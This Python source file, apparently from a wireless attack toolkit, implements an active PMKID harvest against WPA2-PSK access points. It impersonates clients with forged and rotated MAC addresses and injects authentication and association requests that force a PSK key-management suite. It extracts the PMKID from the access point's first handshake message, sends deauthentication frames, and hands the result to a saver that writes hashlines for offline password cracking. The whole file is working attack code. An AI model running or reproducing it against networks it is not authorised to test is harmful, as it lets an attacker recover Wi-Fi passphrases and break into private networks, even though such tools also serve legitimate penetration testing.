"""PMKID harvest attack (hcxdumptool-style, native).

Sequence per attempt:
    1. Inject Auth Req (Open System, seq=1) from a forged client MAC.
    2. Listen briefly for Auth Resp (status=0 means the AP will engage).
    3. Inject Assoc Req carrying a forced-PSK RSN IE (the AP's ciphers, AKM=PSK)
       + SSID + rates, a client selects one AKM, and PSK is what yields a
       harvestable PMKID; we bail first if the AP offers no PSK AKM.
    4. Wait for the AP's EAPOL M1. Many WPA2-PSK APs ship a PMKID KDE in
       the Key Data. The existing frame parser surfaces it as
       ``parsed['eapol_pmkid']`` and the WlanInterface populates
       ``AP.handshakes[source].pmkid`` for free.
    5. Deauth the AP and stop the moment M1 arrives. M1 is terminal: we can't
       send M2 (no PSK for its MIC), so a PMKID-less M1 means this AP exposes
       none. Give up rather than retry the same empty M1, and even on success
       the deauth frees the AP from retransmitting M1 for ~5 s. We only rotate
       the MAC and retry when the AP stays *silent* (a lost Auth/Assoc).

The attack returns the harvested 16-byte PMKID, or ``None`` if the AP answers
with a PMKID-less M1 (or never answers). Cracker-side, the existing
``persist.save`` (``HcFiles``) writes a ``WPA*01*…`` hashline whenever
``hs.pmkid`` is set.
"""

from __future__ import annotations

import asyncio
import enum
import logging
import time
from typing import Optional

from wifit3.models import AccessPoint
from wifit3.dot11 import build_deauth, mac_to_str, str_to_mac
from wifit3.dot11.ie import force_psk_akm, GENERIC_RSN_IE
from wifit3.dot11.pmf import PmfPosture
from wifit3.dot11.rsn import AKM_PSK

from . import treelog
from .campaign import Campaign
from wifit3.wlan.array import WlanArray
from wifit3.wlan.interface import WlanInterface
from wifit3.wlan.station import Association

logger = logging.getLogger(__name__)


class PmkidFail(enum.Enum):
    """Why a PMKID harvest failed."""
    PMF_REQUIRED = "pmf_required"   # AP only associates protected (802.11w) clients
    PMF_INVALID = "pmf_invalid"       # AP advertises contradictory MFPC/MFPR bits
    NO_PSK_AKM = "no_psk_akm"       # AP offers no PSK AKM to harvest (e.g. SAE-only)
    NO_KDE = "no_kde"               # M1 arrived but carried no PMKID KDE
    NO_RESPONSE = "no_response"     # never got an M1 (AP stayed silent)


# Only plain PSK: the active harvester forces AKM=PSK and stops at M1, so it yields the HMAC-SHA1
# PMKID alone. (FT-PSK/PSK-SHA256 PMKIDs also crack but need an M2; see crack.handshake.crackable_pmkid_akm.)
_HARVESTABLE_AKMS = (AKM_PSK,)


class PmkidHarvestAttack(Campaign):
    """Run a PMKID harvest against a single AP."""

    button_id = "btn-pmkid"
    key = "pmkid"
    stoppable = True
    idle_label = "PMKID"
    run_label = "Stop PMKID"
    idle_variant = "primary"
    run_variant = "error"

    @classmethod
    def visible(cls, ap) -> bool:
        """Shown when the AP's RSN element advertises a harvestable (PSK) AKM, OR when its
        encryption isn't confirmed yet. Hidden for WPA1: the PMKID is an RSN KDE."""
        akms = set(ap.akm_suites)
        if set(_HARVESTABLE_AKMS) & akms and ap.rsn_valid:
            return True   # confirmed harvestable PSK
        if akms:
            return False  # confirmed AKM(s), none harvestable
        return ap.encryption in (None, "Unknown")  # unconfirmed → disabled

    @classmethod
    def ineligible_reason(cls, ap) -> Optional[str]:
        """None (enabled) once a PSK AKM is confirmed and the SSID is known."""
        if ap.is_hidden:
            return "hidden SSID: can't associate"
        if set(_HARVESTABLE_AKMS) & set(ap.akm_suites):
            return None
        return "encryption not confirmed yet (no beacon RSN)"

    def status_under_card(self) -> str:
        return "● PMKID"

    def status_headlines(self, vault) -> list[str]:
        if self.pmkid:
            return ["[black bold on green] ✓ PMKID harvested [/black bold on green]",
                    "[dim]saved to captures/[/dim]"]
        if self.fail_reason:
            return ["[bold red]● PMKID harvest failed[/bold red]",
                    f"[dim]{self.fail_reason.value}[/dim]"]
        if self.source_mac is None:
            return ["[bold cyan]● Harvesting PMKID[/bold cyan]"]
        return ["[bold cyan]● Harvesting PMKID[/bold cyan]",
                f"[dim]authenticating as {self.client_mac}[/dim]"]

    def __init__(self, array: WlanArray, ap: AccessPoint, *,
                 attempts: int = 3, m1_timeout: float = 2.0):
        super().__init__(array, ap)
        self.bssid_bytes = str_to_mac(ap.bssid)
        self.source_mac: Optional[bytes] = None
        self.attempts = attempts
        self.m1_timeout = m1_timeout
        self.fail_reason: Optional[PmkidFail] = None
        self.pmkid: Optional[bytes] = None
        # The Assoc RSN IE (single AKM=PSK), rebuilt from the AP's ciphers.
        self._assoc_rsn_ie: bytes = GENERIC_RSN_IE

    @property
    def client_mac(self) -> str:
        """The forged STA MAC we currently impersonate."""
        return mac_to_str(self.source_mac)

    # ---- Frame builders -----------------------------------------------------

    def _build_deauth(self) -> bytes:
        """802.11 Deauthentication (reason 3 = STA leaving) from our forged MAC to the AP."""
        return build_deauth(self.bssid_bytes, self.source_mac, self.bssid_bytes, 3)

    # ---- Driver -------------------------------------------------------------

    def _received_m1(self):
        """The parser-created Handshake for our forged MAC on this AP once M1 lands."""
        ap_state = self.array.access_points.get(self.ap.bssid.lower())
        if not ap_state:
            return None
        return ap_state.handshakes.get(mac_to_str(self.source_mac))

    async def _send_leaving_deauth(self, iface: WlanInterface, count: int = 3) -> None:
        """Deauth the AP (×count) the instant we have M1 (we're done)."""
        frame = self._build_deauth()
        for _ in range(count):
            await iface.send_no_wait(frame)
            await asyncio.sleep(0.003)

    async def _loop(self) -> None:
        """Try up to ``self.attempts`` association rounds."""
        self.fail_reason = None

        posture = self.ap.pmf_posture
        if posture is PmfPosture.REQUIRED:
            self.fail_reason = PmkidFail.PMF_REQUIRED
        elif posture is PmfPosture.INVALID:
            self.fail_reason = PmkidFail.PMF_INVALID
        if self.fail_reason is not None:
            logger.info("[PMKID] %s has %s PMF, skipping.", self.ap.bssid, posture)
            return

        # Force a single AKM = PSK in our Assoc IE
        akm = next((a for a in _HARVESTABLE_AKMS
                    if a in (self.ap.akm_suites or ())), None)
        if akm is None:
            self.fail_reason = PmkidFail.NO_PSK_AKM
            logger.info("[PMKID] %s offers no PSK AKM (akm_suites=%s), can't harvest.",
                        self.ap.bssid, self.ap.akm_suites)
            return
        # The generic is a valid RSN IE
        base_rsn = self.ap.rsn_ie or GENERIC_RSN_IE
        self._assoc_rsn_ie = (
            force_psk_akm(base_rsn, akm, pmf_capable=self.ap.pmf_capable) or GENERIC_RSN_IE
        )
        logger.info("[PMKID] forged Assoc RSN IE (AKM→PSK 0x%02x, mfp_capable=%s): %s",
                    akm, self.ap.pmf_capable, self._assoc_rsn_ie.hex())

        lease = self.array.lease(channel=self.ap.channel, bssid=self.bssid_bytes)
        async with lease as iface:
            self.source_mac = lease.active_monitor_mac
            for attempt in range(1, self.attempts + 1):
                if self.stopped:
                    return
                if attempt > 1:
                    self.source_mac = await lease.set_random_mac()
                logger.info(
                    f"[PMKID] Attempt {attempt}/{self.attempts}: Auth + Assoc Req to "
                    f"{self.ap.bssid} as {mac_to_str(self.source_mac)}"
                )
                self.log(treelog.branch(f"Auth → Assoc [dim bold](client: {self.client_mac})[/dim bold]"
                                        + (f" [dim](retry {attempt})[/dim]" if attempt > 1 else "")))
                assoc = Association(iface, self.ap.bssid, self.ap.ssid_bytes or b"",
                                    self.ap, our_mac=self.source_mac,
                                    assoc_trailer_ies=self._assoc_rsn_ie,
                                    should_stop=lambda: self.stopped,
                                    beacon_frame=self.ap.last_beacon_frame)
                assoc.start()
                try:
                    await assoc.associate()
                finally:
                    assoc.stop()

                # Poll the parser-populated handshake dict for our forged MAC's M1.
                deadline = time.time() + self.m1_timeout
                while time.time() < deadline:
                    if self.stopped:
                        return
                    hs = self._received_m1()
                    if hs is not None:
                        await self._send_leaving_deauth(iface)
                        await asyncio.sleep(0.5)
                        if hs.pmkid:
                            if hs.pmkid_akm is None:
                                hs.pmkid_akm = AKM_PSK    # we negotiated PSK in our Assoc
                            logger.info(
                                f"[PMKID] Harvested {hs.pmkid.hex()} from {self.ap.bssid} "
                                f"(STA {mac_to_str(self.source_mac)})"
                            )
                            self.log(treelog.branch("[bold]M1[/bold] received: "
                                                    "[bright_green]PMKID present[/bright_green]"))
                            self.pmkid = hs.pmkid
                            return
                        self.fail_reason = PmkidFail.NO_KDE
                        logger.info(
                            f"[PMKID] {self.ap.bssid} answered with a PMKID-less M1: "
                            f"this AP doesn't expose one; not retrying."
                        )
                        return
                    await asyncio.sleep(0.05)

                logger.info(
                    f"[PMKID] Attempt {attempt}: no M1 (AP silent), rotating MAC and retrying."
                )
                if attempt < self.attempts:
                    self.log(treelog.branch("[black bold on orange1] M1 not received [/black bold on orange1] "
                                            "[dim](AP silent, retrying…)[/dim]"))

        self.fail_reason = PmkidFail.NO_RESPONSE
